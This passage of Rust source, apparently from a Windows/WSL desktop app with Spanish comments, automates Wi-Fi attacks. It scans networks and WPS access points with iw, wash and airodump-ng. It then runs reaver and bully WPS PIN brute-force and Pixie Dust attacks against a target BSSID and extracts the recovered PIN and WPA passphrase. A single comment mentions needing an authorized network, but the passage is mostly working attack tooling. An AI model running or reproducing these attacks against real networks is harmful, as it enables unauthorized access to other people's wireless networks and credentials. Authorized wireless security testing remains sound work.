    for line in text.lines() {
        let t = line.trim();
        if t.starts_with("Station MAC") {
            in_sta = true;
            continue;
        }
        if in_sta {
            continue;
        }
        let p: Vec<&str> = t.split(',').map(|s| s.trim()).collect();
        if p.len() < 14 || p[0].len() != 17 {
            continue;
        }
        let bssid = p[0].to_uppercase();
        if bssid == "00:00:00:00:00:00" {
            continue;
        }
        let channel = p[3].parse::<i32>().unwrap_or(0);
        if channel <= 0 {
            continue;
        }
        let essid = p.get(13).unwrap_or(&"").trim().to_string();
        out.push(LinuxAp {
            bssid,
            essid,
            channel: channel as u8,
            freq: 0,
            signal: 0,
        });
    }
    out
}

#[command]
pub fn linux_engine_status() -> LinuxStatus {
    let _guard = rf_guard();
    let d = distro();
    let active = active_antenna_id();
    let other = other_antenna_id(&active).to_string();
    let mut ids = vec![active.clone()];
    if !other.eq_ignore_ascii_case(&active) {
        ids.push(other);
    }
    let mut last: Option<LinuxStatus> = None;
    for (idx, id) in ids.iter().enumerate() {
        let wait = antenna_backoff_remaining(id);
        if wait > 0 {
            if last.is_none() {
                last = Some(LinuxStatus {
                    ready: false,
                    distro: d.clone(),
                    kernel: String::new(),
                    interfaces: vec![],
                    message: format!("antena {id} en espera ({wait}s) tras fallo de probe/attach; se reintentar\u{e1} sola"),
                });
            }
            continue;
        }
        let busid = match antenna_busid_for(id) {
            Ok(b) => b,
            Err(e) => {
                if last.is_none() {
                    last = Some(LinuxStatus {
                        ready: false,
                        distro: d.clone(),
                        kernel: String::new(),
                        interfaces: vec![],
                        message: format!("❌ {e}"),
                    });
                }
                continue;
            }
        };
        // Una sola invocación: adjunta, lee kernel/interfaces y deja la antena
        // adjunta en WSL (reutilizable; no se libera por `-p 0` ambiguo).
        let script = format!(
            "{}uname -r; iw dev 2>/dev/null | awk '/Interface/ {{print \"IF:\" $2}}'; {}",
            attach_and_iface(id, &busid),
            detach_script(&busid)
        );
        match run_script_quiet(&script) {
            Ok(out) => {
                let kernel = out
                    .lines()
                    .find(|l| l.contains("microsoft") || (l.contains('-') && !l.starts_with("IF:") && !l.starts_with("HOST=") && !l.contains("SIN_ANTENA")))
                    .unwrap_or("")
                    .trim()
                    .to_string();
                let interfaces: Vec<String> = out
                    .lines()
                    .filter_map(|l| l.strip_prefix("IF:"))
                    .map(|s| s.trim().to_string())
                    .collect();
                let ready = !kernel.is_empty() && !out.contains("SIN_ANTENA");
                if ready {
                    clear_antenna_down(id);
                    if idx > 0 {
                        remember_antenna(id);
                    }
                    let antena = if interfaces.is_empty() {
                        "antena no visible tras adjuntar".to_string()
                    } else {
                        "antena adjunta en WSL (reutilizada; no se libera)".to_string()
                    };
                    let fallback = if idx > 0 {
                        format!("antena preferida {active} no responde; usando respaldo {id} (real). ")
                    } else {
                        String::new()
                    };
                    let message = format!(
                        "Motor Linux listo: {} · kernel {} · {}{} · interfaces: {}",
                        d,
                        kernel,
                        fallback,
                        antena,
                        if interfaces.is_empty() { "ninguna".to_string() } else { interfaces.join(", ") }
                    );
                    return LinuxStatus { ready, distro: d, kernel, interfaces, message };
                }
                if out.contains("SIN_ANTENA") {
                    mark_antenna_down(id);
                }
                last = Some(LinuxStatus {
                    ready: false,
                    distro: d.clone(),
                    kernel,
                    interfaces,
                    message: format!("Motor Linux no disponible: {}", first_lines(&out, 4)),
                });
            }
            Err(e) => {
                last = Some(LinuxStatus { ready: false, distro: d.clone(), kernel: String::new(), interfaces: vec![], message: e });
            }
        }
    }
    last.unwrap_or(LinuxStatus {
        ready: false,
        distro: d,
        kernel: String::new(),
        interfaces: vec![],
        message: "❌ sin antenas soportadas".into(),
    })
}

fn iw_scan_result(out: &str, label: &str) -> LinuxResult {
    if out.contains("SIN_ANTENA") {
        let mut r = LinuxResult::fail(sin_antena_message(out));
        // Conservar la salida: scan_networks_blocking la usa para marcar la
        // antena en backoff si el attach/probe fallo (SIN_ANTENA).
        r.output = out.to_string();
        return r;
    }
    let networks = parse_iw_scan(out);
    if networks.is_empty() {
        return LinuxResult {
            success: false,
            message: format!("Linux (iw {label}): sin redes. Salida: {}", first_lines(out, 6)),
            output: out.to_string(),
            ..Default::default()
        };
    }
    LinuxResult {
        success: true,
        message: format!("Linux (iw {label}): {} red(es) escaneadas.", networks.len()),
        networks,
        output: out.to_string(),
        ..Default::default()
    }
}

fn iw_scan_with_mode(id: &str, busid: &str, mode: &str, label: &str) -> LinuxResult {
    let script = format!("{}{}iw dev \"$iface\" scan 2>&1; {}", attach_and_iface(id, busid), mode, detach_script(busid));
    match run_script_quiet(&script) {
        Ok(out) => iw_scan_result(&out, label),
        Err(e) => LinuxResult::fail(e),
    }
}

fn scan_with_antenna(id: &str, busid: &str) -> LinuxResult {
    // RT73 por USB/IP: `iw scan` en monitor devuelve -95 (medido); va directo a
    // gestionado para no hacer el ciclo down/monitor/up en cada escaneo.
    if id.eq_ignore_ascii_case("148f:2573") {
        return iw_scan_with_mode(id, busid, SET_MANAGED, "gestionado");
    }
    // AIC: monitor primero (ruta histórica, necesaria para 5 GHz). Si no
    // devuelve redes se reintenta en gestionado.
    let mon = iw_scan_with_mode(id, busid, SET_MONITOR, "monitor");
    // Si la antena no existe / probe fallo (SIN_ANTENA), el fallback a
    // gestionado repetia el ciclo de attach completo (~15 s): no sirve.
    if mon.success || mon.output.contains("SIN_ANTENA") {
        return mon;
    }
    iw_scan_with_mode(id, busid, SET_MANAGED, "gestionado")
}

/// Fusiona redes de varios escaneos por BSSID: conserva la señal más fuerte y
/// completa datos WPS (si una antena vio el IE WPS y la otra no, gana el IE).
fn merge_network_lists(acc: &mut Vec<LinuxNetwork>, incoming: Vec<LinuxNetwork>) {
    for n in incoming {
        if let Some(cur) = acc.iter_mut().find(|x| x.bssid.eq_ignore_ascii_case(&n.bssid)) {
            if n.wps_known && (!cur.wps_known || cur.wps_version.is_empty()) {
                cur.wps_known = true;
                if !n.wps_version.is_empty() {
                    cur.wps_version = n.wps_version.clone();
                }
                if cur.wps_config_methods.is_none() {
                    cur.wps_config_methods = n.wps_config_methods;
                }
                if cur.wps_password_id.is_none() {
                    cur.wps_password_id = n.wps_password_id;
                }
                if cur.wps_state.is_none() {
                    cur.wps_state = n.wps_state;
                }
                cur.wps_locked = cur.wps_locked || n.wps_locked;
                cur.wps_selected_registrar = cur.wps_selected_registrar || n.wps_selected_registrar;
                cur.wps_seen = false;
            } else if !n.wps_known && !cur.wps_known {
                cur.wps_seen = cur.wps_seen || n.wps_seen;
            } else if cur.wps_state.is_none() {
                cur.wps_state = n.wps_state;
            }
            if n.signal > cur.signal {
                cur.signal = n.signal;
                if !n.ssid.is_empty() {
                    cur.ssid = n.ssid.clone();
                }
            }
            if cur.ssid.is_empty() && !n.ssid.is_empty() {
                cur.ssid = n.ssid.clone();
            }
            if cur.channel == 0 && n.channel != 0 {
                cur.channel = n.channel;
                cur.freq = n.freq;
            }
            if cur.security.is_empty() && !n.security.is_empty() {
                cur.security = n.security.clone();
            }
            if cur.station_count.is_none() {
                cur.station_count = n.station_count;
            }
        } else {
            acc.push(n);
        }
    }
}

fn scan_networks_blocking() -> LinuxResult {
    let _guard = rf_guard();
    let active = active_antenna_id();
    let other = other_antenna_id(&active).to_string();
    let mut ids = vec![active];
    if !other.eq_ignore_ascii_case(&ids[0]) {
        ids.push(other);
    }
    let mut merged: Vec<LinuxNetwork> = Vec::new();
    let mut outputs: Vec<String> = Vec::new();
    let mut last = LinuxResult::fail("Sin antenas para escanear".to_string());
    for (idx, id) in ids.iter().enumerate() {
        // La segunda antena solo se usa como respaldo o para completar una
        // banda que la principal no vio (p.ej. RT73 solo da 2,4; AIC completa
        // 5 GHz, y al revés). Si la principal ya trajo ambas bandas, se acaba.
        if idx > 0 {
            let has24 = merged.iter().any(|n| n.channel > 0 && n.channel <= 14);
            let has5 = merged.iter().any(|n| n.channel > 14);
            if has24 && has5 {
                break;
            }
        }
        // Antena en backoff tras fallo de attach/probe: no bloquear el escaneo
        // 30 s otra vez; se reintentar\u{e1} sola pasado el plazo.
        let wait = antenna_backoff_remaining(id);
        if wait > 0 {
            outputs.push(format!("[antena {id}] en espera ({wait}s) tras fallo de probe/attach; no se reintenta ahora"));
            if last.success == false && last.message == "Sin antenas para escanear" {
                last = LinuxResult::fail(format!("antena {id} en espera ({wait}s) tras fallo de probe/attach"));
            }
            continue;
        }
        let busid = match antenna_busid_for(id) {
            Ok(b) => b,
            Err(e) => {
                if idx == 0 {
                    last = LinuxResult::fail(e);
                }
                continue;
            }
        };
        let r = scan_with_antenna(id, &busid);
        outputs.push(format!("[antena {id}] {}\n{}", r.message, r.output));
        if r.success && !r.networks.is_empty() {
            clear_antenna_down(id);
            let was_empty = merged.is_empty();
            merge_network_lists(&mut merged, r.networks);
            // La primaria fall� (p. ej. AIC -110) y la otra antena trajo redes
            // reales: fijarla como activa para captura/WPS/clientes.
            if idx > 0 && was_empty {
                remember_antenna(id);
            }
        } else {
            if r.output.contains("SIN_ANTENA") {
                mark_antenna_down(id);
            }
            last = r;
        }
    }
    if merged.is_empty() {
        return last;
    }
    let wps_n = merged.iter().filter(|n| n.wps_known).count();
    let wps_open = merged.iter().filter(|n| n.wps_known && !n.wps_locked).count();
    LinuxResult {
        success: true,
        message: format!(
            "Linux (iw): {} red(es) escaneadas · {} con IE WPS ({} abierta(s)), {} medidas sin IE WPS.",
            merged.len(),
            wps_n,
            wps_open,
            merged.len() - wps_n
        ),
        networks: merged,
        output: outputs.join("\n"),
        ..Default::default()
    }
}

#[command]
pub async fn linux_scan_networks() -> LinuxResult {
    tauri::async_runtime::spawn_blocking(scan_networks_blocking)
        .await
        .unwrap_or_else(|_| LinuxResult::fail("join error".into()))
}

/// Deduplica entradas de wash por BSSID conservando la que tenga más datos
/// (versión no vacía, bloqueo). Evita filas dobles si wash repite un AP entre
/// la pasada 2,4 GHz y la de 5 GHz.
fn dedup_wash(entries: Vec<LinuxWpsEntry>) -> Vec<LinuxWpsEntry> {
    let mut out: Vec<LinuxWpsEntry> = Vec::new();
    for e in entries {
        if let Some(cur) = out.iter_mut().find(|x| x.bssid.eq_ignore_ascii_case(&e.bssid)) {
            if cur.wps_version.is_empty() && !e.wps_version.is_empty() {
                cur.wps_version = e.wps_version.clone();
            }
            if cur.essid.is_empty() && !e.essid.is_empty() {
                cur.essid = e.essid.clone();
            }
            if cur.channel == 0 && e.channel != 0 {
                cur.channel = e.channel;
            }
            if cur.vendor.is_empty() && !e.vendor.is_empty() {
                cur.vendor = e.vendor.clone();
            }
            if cur.wps_config_methods.is_none() {
                cur.wps_config_methods = e.wps_config_methods;
            }
            if cur.wps_password_id.is_none() {
                cur.wps_password_id = e.wps_password_id;
            }
            if cur.wps_state.is_none() {
                cur.wps_state = e.wps_state;
            }
            cur.wps_locked = cur.wps_locked || e.wps_locked;
            cur.wps_selected_registrar = cur.wps_selected_registrar || e.wps_selected_registrar;
        } else {
            out.push(e);
        }
    }
    out
}

fn wps_scan_blocking(seconds: u64) -> LinuxResult {
    let _guard = rf_guard();
    let secs = seconds.clamp(5, 120);
    let rf_id = active_antenna_id();
    let busid = match antenna_busid_for(&rf_id) {
        Ok(b) => b,
        Err(e) => return LinuxResult::fail(format!("❌ {e}")),
    };
    // wash sin flags usa solo 2,4 GHz; `-5` solo 5 GHz. En una antena
    // dual-band (AIC) hay que hacer DOS pasadas para ver WPS real en ambas
    // bandas; antes solo se pasaba `-5` y las redes 2,4 desaparecían. En RT73
    // (solo 2,4) se hace solo la pasada -2.
    let (cancel_file, cancel_wsl) = linux_cancel_paths();
    let _ = std::fs::remove_file(&cancel_file);
    let script = format!(
        "{}{}rm -f /tmp/uifipill_wash_cancel.log; \
         run_wash() {{ \
           timeout {secs} wash -i \"$iface\" \"$@\" 2>&1 & wp=$!; \
           while kill -0 $wp 2>/dev/null; do \
             if [ -f '{cancel_wsl}' ]; then kill $wp 2>/dev/null; echo WASH_CANCELADO; break; fi; \
             sleep 1; \
           done; \
           wait $wp 2>/dev/null; \
         }}; \
         drv=$(readlink -f \"/sys/class/net/$iface/device/driver\" 2>/dev/null); \
         case \"$drv\" in \
           *aic8800*) \
             echo '--- wash 2.4 GHz ---'; run_wash -j -2; \
             if [ ! -f '{cancel_wsl}' ]; then echo '--- wash 5 GHz ---'; run_wash -j -5; fi; \
             ;; \
           *) echo '--- wash 2.4 GHz ---'; run_wash -j -2; ;; \
         esac; {}",
        attach_and_iface(&rf_id, &busid),
        SET_MONITOR,
        detach_script(&busid)
    );
    match run_script(&script) {
        Ok(out) => {
            if out.contains("SIN_ANTENA") {
                return LinuxResult::fail(sin_antena_message(&out));
            }
            if out.contains("pcap_activate status -5") || out.contains("No such device exists") {
                let iface = out
                    .lines()
                    .find(|l| l.contains("LINUX_IFACE="))
                    .unwrap_or("(sin LINUX_IFACE)");
                return LinuxResult::fail(format!(
                    "❌ La antena no expone interfaz para pcap (pcap_activate -5). {iface} \
                     Revisa «Estado motor Linux» y vuelve a adjuntar; si persiste, el driver/firmware \
                     no creó la interfaz en modo monitor. Salida: {}",
                    first_lines(&out, 12)
                ));
            }
            if out.contains("WASH_CANCELADO") {
                return LinuxResult {
                    success: false,
                    message: "⏹ wash cancelado por el usuario (Detener).".into(),
                    output: out,
                    ..Default::default()
                };
            }
            let wps = dedup_wash(parse_wash(&out));
            if wps.is_empty() {
                return LinuxResult {
                    success: false,
                    message: format!("Linux (wash): sin APs WPS en {secs}s por banda. Salida: {}", first_lines(&out, 4)),
                    output: out,
                    ..Default::default()
                };
            }
            let open = wps.iter().filter(|w| !w.wps_locked).count();
            let bands = if out.contains("--- wash 5 GHz ---") { "2,4+5 GHz" } else { "2,4 GHz" };
            LinuxResult {
                success: true,
                message: format!("Linux (wash): {} AP(s) con WPS ({open} abierta(s), {bands}).", wps.len()),
                wps,
                output: out,
                ..Default::default()
            }
        }
        Err(e) => LinuxResult::fail(e),
    }
}

#[command]
pub async fn linux_wps_scan(seconds: Option<u64>) -> LinuxResult {
    let secs = seconds.unwrap_or(20);
    tauri::async_runtime::spawn_blocking(move || wps_scan_blocking(secs))
        .await
        .unwrap_or_else(|_| LinuxResult::fail("join error".into()))
}

fn clients_scan_blocking(channel: u8, seconds: u64) -> LinuxResult {
    let _guard = rf_guard();
    let secs = seconds.clamp(5, 120);
    let rf_id = active_antenna_id();
    let busid = match antenna_busid_for(&rf_id) {
        Ok(b) => b,
        Err(e) => return LinuxResult::fail(format!("❌ {e}")),
    };
    let ch_arg = if channel == 0 { String::new() } else { format!("-c {channel} ") };
    let (cancel_file, cancel_wsl) = linux_cancel_paths();
    let _ = std::fs::remove_file(&cancel_file);
    let script = format!(
        "{}{}rm -f /tmp/uifipill_cli-* /tmp/uifipill_cli.err /tmp/uifipill_cli.stdout; \
         timeout {secs} airodump-ng {ch_arg}-i \"$iface\" --output-format csv -w /tmp/uifipill_cli >/dev/null 2>/tmp/uifipill_cli.err & apid=$!; \
         while kill -0 $apid 2>/dev/null; do \
           if [ -f '{cancel_wsl}' ]; then kill $apid 2>/dev/null; echo CLIENTS_CANCELADO; break; fi; \
           sleep 1; \
         done; \
         wait $apid 2>/dev/null; echo \"EXIT=$?\"; sleep 2; \
         echo '--- CSV ---'; cat /tmp/uifipill_cli-01.csv 2>/dev/null; \
         echo '--- AIRODUMP ERR ---'; head -30 /tmp/uifipill_cli.err 2>/dev/null; {}",
        attach_and_iface(&rf_id, &busid),
        SET_MONITOR,
        detach_script(&busid)
    );
    match run_script_quiet(&script) {
        Ok(out) => {
            if out.contains("SIN_ANTENA") {
                return LinuxResult::fail(sin_antena_message(&out));
            }
            if out.contains("pcap_activate status -5") || out.contains("No such device exists") {
                let iface = out
                    .lines()
                    .find(|l| l.contains("LINUX_IFACE="))
                    .unwrap_or("(sin LINUX_IFACE)");
                return LinuxResult::fail(format!(
                    "❌ La antena no expone interfaz para pcap (pcap_activate -5). {iface} \
                     Revisa «Estado motor Linux» y vuelve a adjuntar; si persiste, el driver/firmware \
                     no creó la interfaz en modo monitor. Salida: {}",
                    first_lines(&out, 12)
                ));
            }
            if out.contains("CLIENTS_CANCELADO") {
                return LinuxResult {
                    success: false,
                    message: "⏹ airodump cancelado por el usuario (Detener).".into(),
                    output: out,
                    ..Default::default()
                };
            }
            let clients = parse_airodump_csv(&out);
            let aps = parse_airodump_aps(&out);
            if clients.is_empty() {
                return LinuxResult {
                    success: false,
                    message: format!(
                        "Linux (airodump): sin clientes en {secs}s (canal {}). Salida: {}",
                        if channel == 0 { "auto".to_string() } else { channel.to_string() },
                        first_lines(&out, 15)
                    ),
                    aps,
                    output: out,
                    ..Default::default()
                };
            }
            let mut macs: Vec<String> = clients.iter().map(|c| c.mac.clone()).collect();
            macs.sort();
            macs.dedup();
            LinuxResult {
                success: true,
                message: format!("Linux (airodump): {} cliente(s) únicos en {secs}s.", macs.len()),
                clients,
                aps,
                output: out,
                ..Default::default()
            }
        }
        Err(e) => LinuxResult::fail(e),
    }
}

#[command]
pub async fn linux_clients_scan(channel: u8, seconds: Option<u64>) -> LinuxResult {
    let secs = seconds.unwrap_or(20);
    tauri::async_runtime::spawn_blocking(move || clients_scan_blocking(channel, secs))
        .await
        .unwrap_or_else(|_| LinuxResult::fail("join error".into()))
}

#[derive(Serialize, Default)]
pub struct LinuxReaverResult {
    pub success: bool,
    pub pin: Option<String>,
    pub psk: Option<String>,
    pub message: String,
    pub output: String,
}

fn valid_mac(s: &str) -> bool {
    let parts: Vec<&str> = s.split(':').collect();
    parts.len() == 6 && parts.iter().all(|p| p.len() == 2 && p.chars().all(|c| c.is_ascii_hexdigit()))
}

/// Extrae PIN/PSK de la salida de reaver (líneas `WPS PIN: '...'` / `WPA PSK: '...'`).
fn parse_reaver_output(text: &str) -> (Option<String>, Option<String>) {
    let mut pin = None;
    let mut psk = None;
    for line in text.lines() {
        let t = line.trim();
        if let Some(v) = t.split("WPS PIN:").nth(1) {
            let v = v.trim().trim_matches('\'').split_whitespace().next().unwrap_or("").trim_matches('\'');
            if v.len() >= 7 && v.chars().all(|c| c.is_ascii_digit()) {
                pin = Some(v.to_string());
            }
        }
        if let Some(v) = t.split("WPA PSK:").nth(1) {
            let v = v.trim().trim_matches('\'').to_string();
            if !v.is_empty() {
                psk = Some(v);
            }
        }
    }
    (pin, psk)
}

fn win_path_to_wsl(p: &str) -> String {
    let b = p.as_bytes();
    if b.len() >= 3 && b[1] == b':' {
        let drive = (b[0] as char).to_ascii_lowercase();
        let rest = p[2..].replace('\\', "/");
        return format!("/mnt/{drive}{rest}");
    }
    p.replace('\\', "/")
}

/// Fichero de cancelación compartido por reaver/captura/airplay: la UI lo
/// escribe con `linux_cancel` (Detener) y los scripts lo sondean para matar el
/// proceso en curso sin esperar al timeout.
fn linux_cancel_paths() -> (std::path::PathBuf, String) {
    let (_, cancel_file) = crate::usb_raw::wps_temp_paths();
    let wsl = win_path_to_wsl(&cancel_file.to_string_lossy());
    (cancel_file, wsl)
}

/// Detener para el motor Linux: escribe la bandera de cancelación que leen
/// reaver, `linux_capture_pcap` y `linux_airplay`. Best-effort e idempotente.
#[command]
pub fn linux_cancel() -> bool {
    let (cancel_file, _) = linux_cancel_paths();
    std::fs::write(&cancel_file, "1").is_ok()
}

/// Verifica si una herramienta existe dentro del distro WSL (`which <tool>`).
fn which_tool(tool: &str) -> bool {
    let out = crate::process_util::hidden_command("wsl.exe")
        .args(["-d", &distro(), "--exec", "which", tool])
        .output();
    match out {
        Ok(o) => o.status.success(),
        Err(_) => false,
    }
}

/// Estado de las herramientas WPS dentro del distro WSL (`uifipill-wps`).
#[derive(Serialize, Default)]
pub struct LinuxToolsStatus {
    pub reaver: bool,
    pub bully: bool,
    pub pixiewps: bool,
    pub wash: bool,
    pub airodump_ng: bool,
    pub iw: bool,
    pub message: String,
}

/// Comando de diagnóstico: lista qué herramientas WPS están instaladas en WSL.
#[command]
pub async fn linux_tools_check() -> LinuxToolsStatus {
    let reaver = which_tool("reaver");
    let bully = which_tool("bully");
    let pixiewps = which_tool("pixiewps");
    let wash = which_tool("wash");
    let airodump_ng = which_tool("airodump-ng");
    let iw = which_tool("iw");
    let mut missing: Vec<&str> = Vec::new();
    if !reaver { missing.push("reaver"); }
    if !bully { missing.push("bully"); }
    if !pixiewps { missing.push("pixiewps"); }
    if !wash { missing.push("wash"); }
    if !airodump_ng { missing.push("airodump-ng"); }
    if !iw { missing.push("iw"); }
    let message = if missing.is_empty() {
        "Todas las herramientas WPS están instaladas en WSL.".to_string()
    } else {
        format!("Faltan en WSL: {}. Instálalas o se saltarán automáticamente en los ataques.", missing.join(", "))
    };
    LinuxToolsStatus { reaver, bully, pixiewps, wash, airodump_ng, iw, message }
}

fn reaver_blocking(bssid: String, channel: u8, pin: Option<String>, pixie: bool, seconds: u64, antenna_id: &str) -> LinuxReaverResult {
    let _guard = rf_guard();
    if !which_tool("reaver") {
        return LinuxReaverResult {
            message: "❌ reaver no está instalado en WSL (uifipill-wps). Instálalo o se saltará automáticamente.".into(),
            ..Default::default()
        };
    }
    let bssid = bssid.trim().to_lowercase();
    if !valid_mac(&bssid) {
        return LinuxReaverResult { message: "❌ BSSID inválido".into(), ..Default::default() };
    }
    let secs = seconds.clamp(20, 3600);
    let pin_arg = match pin.as_deref().map(|s| s.trim()).filter(|s| !s.is_empty()) {
        Some(p) if (7..=8).contains(&p.len()) && p.chars().all(|c| c.is_ascii_digit()) => format!("-p {p} "),
        Some(p) => return LinuxReaverResult { message: format!("❌ PIN inválido: {p}"), ..Default::default() },
        None => String::new(),
    };
    let pixie_arg = if pixie { "-K 1 " } else { "" };
    let ch_arg = if channel == 0 { String::new() } else { format!("-c {channel} ") };
    // Experimento reaver/AIC (cont.296/298/299): fijar el canal con iw antes
    // de lanzar reaver; el fdrv AIC puede no aplicar el canal que reaver pide
    // por ioctl y quedarse en el último canal de scan/wash. Sin verificar al
    // aire todavía (attach en frío -110); en RT73 es inocuo (mismo canal).
    let chan_set = if channel == 0 {
        String::new()
    } else {
        format!("iw dev \"$iface\" set channel {channel} 2>/dev/null; ")
    };
    let busid = match antenna_busid_for(antenna_id) {
        Ok(b) => b,
        Err(e) => return LinuxReaverResult { message: format!("❌ {e}"), ..Default::default() },
    };
    // Detener (misma bandera que el bucle WPS): el reaver corre en background
    // y se mata si aparece el fichero de cancelación.
    let (cancel_file, cancel_wsl) = linux_cancel_paths();
    let _ = std::fs::remove_file(&cancel_file);
    let script = format!(
        "{}{}{}timeout {secs} reaver -i \"$iface\" -b {bssid} {ch_arg}{pixie_arg}{pin_arg}-vv 2>&1 & rpid=$!; \
         while kill -0 $rpid 2>/dev/null; do \
           if [ -f '{cancel_wsl}' ]; then kill $rpid 2>/dev/null; echo REAVER_CANCELADO; break; fi; \
           sleep 1; \
         done; \
         wait $rpid 2>/dev/null; {}",
        attach_and_iface(antenna_id, &busid),
        SET_MONITOR_MAC,
        chan_set,
        detach_script(&busid)
    );
    match run_script(&script) {
        Ok(out) => {
            if out.contains("SIN_ANTENA") {
                return LinuxReaverResult {
                    message: sin_antena_message(&out),
                    output: out.clone(),
                    ..Default::default()
                };
            }
            let cancelled = out.contains("REAVER_CANCELADO");
            let (pin, psk) = parse_reaver_output(&out);
            let success = pin.is_some() || psk.is_some();
            if out.contains("pcap_activate status -5") || out.contains("No such device exists") {
                let iface = out
                    .lines()
                    .find(|l| l.contains("LINUX_IFACE="))
                    .unwrap_or("(sin LINUX_IFACE)");
                return LinuxReaverResult {
                    message: format!(
                        "❌ La antena no expone interfaz para pcap (pcap_activate -5). {iface} \
                         Revisa «Estado motor Linux» y vuelve a adjuntar; si persiste, el driver/firmware \
                         no creó la interfaz en modo monitor."
                    ),
                    ..Default::default()
                };
            }
            let mut message = if let Some(k) = &psk {
                format!("✅ PSK recuperada: {k}{}", pin.as_ref().map(|p| format!(" (PIN {p})")).unwrap_or_default())
            } else if let Some(p) = &pin {
                format!("🔑 PIN recuperado: {p} (sin PSK de red en la salida)")
            } else if cancelled {
                "⏹ reaver cancelado por el usuario (Detener).".into()
            } else {
                format!("⚠️ reaver sin PIN/PSK en {secs}s (ver salida)")
            };
            if !success && channel > 14 {
                message.push_str(" Nota: 5 GHz con AIC no asocia en este build (TX de assoc); wash/clientes 5 GHz sí funcionan. Para reaver 2,4 usa RT73.");
            }
            LinuxReaverResult { success, pin, psk, message, output: out }
        }
        Err(e) => LinuxReaverResult { message: e, ..Default::default() },
    }
}

/// 1.0.148: ejecuta reaver con una antena concreta sin cambiar el selector
/// global de la UI. Usado por el ruteo WPS cuando el AIC no es vendor/WinUSB.
pub async fn linux_reaver_antenna(
    bssid: String,
    channel: u8,
    antenna_id: String,
    pin: Option<String>,
    pixie: bool,
    seconds: u64,
) -> LinuxReaverResult {
    linux_reaver(bssid, channel, pin, Some(pixie), Some(seconds), Some(antenna_id)).await
}

/// 1.0.148: 2,4 GHz usa RT73 (el AIC 2,4 canal está limitado en este build
/// WSL); 5 GHz usa AIC. Evita que Auto/reaver use AIC en 2,4 por defecto.
fn choose_reaver_antenna(channel: u8) -> &'static str {
    if channel <= 14 { "148f:2573" } else { "a69c:8d83" }
}

fn clamp_reaver_secs(seconds: Option<u64>) -> u64 {
    match seconds {
        Some(s) => s.clamp(20, 3600),
        None => linux_cfg_seconds("linux.reaverSeconds", 300),
    }
}

#[cfg(test)]
mod reaver_secs_tests {
    use super::clamp_reaver_secs;

    #[test]
    fn reaver_secs_uses_passed_value_and_clamps() {
        assert_eq!(clamp_reaver_secs(Some(300)), 300);
        assert_eq!(clamp_reaver_secs(Some(3600)), 3600);
        assert_eq!(clamp_reaver_secs(Some(10)), 20);
        assert_eq!(clamp_reaver_secs(Some(0)), 20);
        assert_eq!(clamp_reaver_secs(Some(3601)), 3600);
    }
}

/// 1.0.148: como `linux_reaver` pero eligiendo RT73 en 2,4 y AIC en 5 GHz.
#[command]
pub async fn linux_reaver_auto(
    bssid: String,
    channel: u8,
    pin: Option<String>,
    pixie: Option<bool>,
    seconds: Option<u64>,
) -> LinuxReaverResult {
    let antenna = choose_reaver_antenna(channel);
    let secs = clamp_reaver_secs(seconds);
    linux_reaver(bssid, channel, pin, Some(pixie.unwrap_or(true)), Some(secs), Some(antenna.to_string())).await
}

/// Ataque WPS con reaver en Linux (acotado por `seconds`, 20-3600 s desde
/// `config/uifipill.json`). Requiere red propia/autorizada: los intentos PIN
/// pueden activar el bloqueo del AP.
#[command]
pub async fn linux_reaver(
    bssid: String,
    channel: u8,
    pin: Option<String>,
    pixie: Option<bool>,
    seconds: Option<u64>,
    antenna: Option<String>,
) -> LinuxReaverResult {
    let pixie = pixie.unwrap_or(true);
    let secs = clamp_reaver_secs(seconds);
    let antenna_id = antenna.unwrap_or_else(active_antenna_id);
    tauri::async_runtime::spawn_blocking(move || reaver_blocking(bssid, channel, pin, pixie, secs, &antenna_id))
        .await
        .unwrap_or_else(|_| LinuxReaverResult { message: "join error".into(), ..Default::default() })
}


#[derive(Serialize, Default)]
pub struct LinuxBullyResult {
    pub success: bool,
    pub pin: Option<String>,
    pub psk: Option<String>,
    pub message: String,
    pub output: String,
}

/// Extrae PIN/PSK de la salida de bully (líneas `Pin is '...'` / `Key is '...'`).
fn parse_bully_output(text: &str) -> (Option<String>, Option<String>) {
    let mut pin = None;
    let mut psk = None;
    for line in text.lines() {
        let t = line.trim();
        if let Some(v) = t.split("Pin is").nth(1) {
            let v = v.trim().trim_matches('\'').split_whitespace().next().unwrap_or("").trim_matches('\'');
            if v.len() >= 7 && v.chars().all(|c| c.is_ascii_digit()) {
                pin = Some(v.to_string());
            }
        }
        if let Some(v) = t.split("Key is").nth(1) {
            let v = v.trim().trim_matches('\'').to_string();
            if !v.is_empty() {
                psk = Some(v);
            }
        }
    }
    (pin, psk)
}

fn bully_blocking(bssid: String, channel: u8, pin: Option<String>, _pixie: bool, seconds: u64, antenna_id: &str) -> LinuxBullyResult {
    let _guard = rf_guard();
    if !which_tool("bully") {
        return LinuxBullyResult {
            message: "❌ bully no está instalado en WSL (uifipill-wps). Instálalo o se saltará automáticamente.".into(),
            ..Default::default()
        };
    }
    let bssid = bssid.trim().to_lowercase();
    if !valid_mac(&bssid) {
        return LinuxBullyResult { message: "❌ BSSID inválido".into(), ..Default::default() };
    }
    let secs = seconds.clamp(20, 3600);
    let pin_arg = match pin.as_deref().map(|s| s.trim()).filter(|s| !s.is_empty()) {
        Some(p) if (7..=8).contains(&p.len()) && p.chars().all(|c| c.is_ascii_digit()) => format!("-p {p} "),
        Some(p) => return LinuxBullyResult { message: format!("❌ PIN inválido: {p}"), ..Default::default() },
        None => String::new(),
    };
    // bully -d usa pixiewps para el ataque offline Pixie Dust tras capturar
    // el intercambio (medido en bully 1.1: `bully --help` lista -d/--pixiewps).
    let pixie_arg = if _pixie { "-d " } else { "" };
    let ch_arg = if channel == 0 { String::new() } else { format!("-c {channel} ") };
    let chan_set = if channel == 0 {
        String::new()
    } else {
        format!("iw dev \"$iface\" set channel {channel} 2>/dev/null; ")
    };
    let busid = match antenna_busid_for(antenna_id) {
        Ok(b) => b,
        Err(e) => return LinuxBullyResult { message: format!("❌ {e}"), ..Default::default() },
    };
    let (cancel_file, cancel_wsl) = linux_cancel_paths();
    let _ = std::fs::remove_file(&cancel_file);
    let script = format!(
        "{}{}{}timeout {secs} bully -i \"$iface\" -b {bssid} {ch_arg}{pixie_arg}{pin_arg}-vvv 2>&1 & bpid=$!; \
         while kill -0 $bpid 2>/dev/null; do \
           if [ -f '{cancel_wsl}' ]; then kill $bpid 2>/dev/null; echo BULLY_CANCELADO; break; fi; \
           sleep 1; \
         done; \
         wait $bpid 2>/dev/null; {}",
        attach_and_iface(antenna_id, &busid),
        SET_MONITOR_MAC,
        chan_set,
        detach_script(&busid)
    );
    match run_script(&script) {
